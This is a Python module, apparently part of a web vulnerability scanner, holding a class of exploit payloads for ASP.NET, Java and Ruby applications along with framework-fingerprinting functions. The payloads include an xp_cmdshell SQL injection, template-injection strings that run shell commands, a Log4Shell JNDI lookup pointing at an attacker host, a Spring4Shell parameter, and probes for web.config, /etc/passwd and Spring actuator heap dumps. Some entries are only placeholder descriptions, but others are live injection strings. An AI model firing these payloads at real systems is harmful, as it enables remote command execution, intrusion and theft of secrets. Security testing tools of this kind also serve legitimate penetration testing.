import re
from typing import Dict, List, Any


class DotNetJavaRubyExploits:
    """ASP.NET, Java, and Ruby specific attack exploits."""

    def generate_dotnet_payloads(self) -> List[Dict]:
        return [
            {'name': 'ViewState Deserialization', 'payload': 'Modify __VIEWSTATE with ysoserial.net payload', 'severity': 'CRITICAL', 'type': 'dotnet'},
            {'name': 'web.config exposure', 'payload': '/web.config or /web.config.bak', 'severity': 'HIGH', 'type': 'dotnet'},
            {'name': 'elmah.axd error log', 'payload': '/elmah.axd — error log with sensitive info', 'severity': 'HIGH', 'type': 'dotnet'},
            {'name': 'trace.axd debug', 'payload': '/trace.axd — request trace with parameters', 'severity': 'HIGH', 'type': 'dotnet'},
            {'name': 'XAML deserialization', 'payload': 'XamlReader.Parse with malicious XAML', 'severity': 'CRITICAL', 'type': 'dotnet'},
            {'name': 'ASP.NET identity bypass', 'payload': 'Modify .ASPXAUTH cookie', 'severity': 'HIGH', 'type': 'dotnet'},
            {'name': 'SOAP injection', 'payload': 'Inject into SOAP XML parameters', 'severity': 'HIGH', 'type': 'dotnet'},
            {'name': 'MS-SQL xp_cmdshell', 'payload': "'; EXEC xp_cmdshell('whoami');--", 'severity': 'CRITICAL', 'type': 'dotnet'},
        ]

    def generate_java_payloads(self) -> List[Dict]:
        return [
            {'name': 'EL Injection', 'payload': '${Runtime.getRuntime().exec("id")}', 'severity': 'CRITICAL', 'type': 'java'},
            {'name': 'OGNL Injection (Struts)', 'payload': '${#context["xwork.MethodAccessor.denyMethodExecution"]=false}', 'severity': 'CRITICAL', 'type': 'java'},
            {'name': 'Log4Shell (JNDI)', 'payload': '${jndi:ldap://attacker.com/exploit}', 'severity': 'CRITICAL', 'type': 'java'},
            {'name': 'Spring4Shell', 'payload': 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=shell', 'severity': 'CRITICAL', 'type': 'java'},
            {'name': 'Spring Boot Actuator', 'payload': '/actuator/env, /actuator/heapdump, /actuator/configprops', 'severity': 'HIGH', 'type': 'java'},
            {'name': 'Java RMI exploitation', 'payload': 'Connect to RMI registry and invoke methods', 'severity': 'HIGH', 'type': 'java'},
            {'name': 'Java deserialization', 'payload': 'ysoserial CommonsCollections payload', 'severity': 'CRITICAL', 'type': 'java'},
            {'name': 'Server-Side Template (Thymeleaf)', 'payload': '__${T(java.lang.Runtime).getRuntime().exec("id")}__', 'severity': 'CRITICAL', 'type': 'java'},
        ]

    def generate_ruby_payloads(self) -> List[Dict]:
        return [
            {'name': 'ERB Template Injection', 'payload': '<%= system("id") %>', 'severity': 'CRITICAL', 'type': 'ruby'},
            {'name': 'Rails YAML deserialization', 'payload': '--- !ruby/object:Gem::Installer\\n i: x', 'severity': 'CRITICAL', 'type': 'ruby'},
            {'name': 'Rails Dynamic Render RCE', 'payload': 'render file: "/etc/passwd"', 'severity': 'CRITICAL', 'type': 'ruby'},
            {'name': 'Ruby send() method invocation', 'payload': 'object.send(:system, "id")', 'severity': 'CRITICAL', 'type': 'ruby'},
            {'name': 'Ruby Marshal deserialization', 'payload': 'Marshal.load with crafted object', 'severity': 'CRITICAL', 'type': 'ruby'},
            {'name': 'Sinatra route bypass', 'payload': 'Access /admin via different HTTP method', 'severity': 'HIGH', 'type': 'ruby'},
        ]

    def detect_dotnet(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        if 'asp.net' in h.get('x-powered-by', '').lower() or 'asp.net' in h.get('x-aspnet-version', '').lower():
            findings.append({'type': 'dotnet_detected', 'severity': 'LOW', 'detail': 'ASP.NET detected', 'confidence': 0.9})
        if '__viewstate' in body.lower():
            findings.append({'type': 'viewstate', 'severity': 'MEDIUM', 'detail': 'ASP.NET ViewState detected — test for deserialization', 'confidence': 0.7})
        return findings

    def detect_java(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        if 'jsp' in body.lower()[:1000] or 'servlet' in h.get('server', '').lower():
            findings.append({'type': 'java_detected', 'severity': 'LOW', 'detail': 'Java/JSP detected', 'confidence': 0.7})
        if 'spring' in body.lower()[:2000]:
            findings.append({'type': 'spring_detected', 'severity': 'LOW', 'detail': 'Spring framework detected — test actuator endpoints', 'confidence': 0.7})
        return findings

    def detect_ruby(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        if 'phusion' in h.get('server', '').lower() or 'passenger' in h.get('server', '').lower():
            findings.append({'type': 'ruby_detected', 'severity': 'LOW', 'detail': 'Ruby/Passenger detected', 'confidence': 0.8})
        if 'csrf-token' in str(h).lower() or 'authenticity_token' in body.lower():
            findings.append({'type': 'rails_detected', 'severity': 'LOW', 'detail': 'Ruby on Rails detected', 'confidence': 0.8})
        return findings
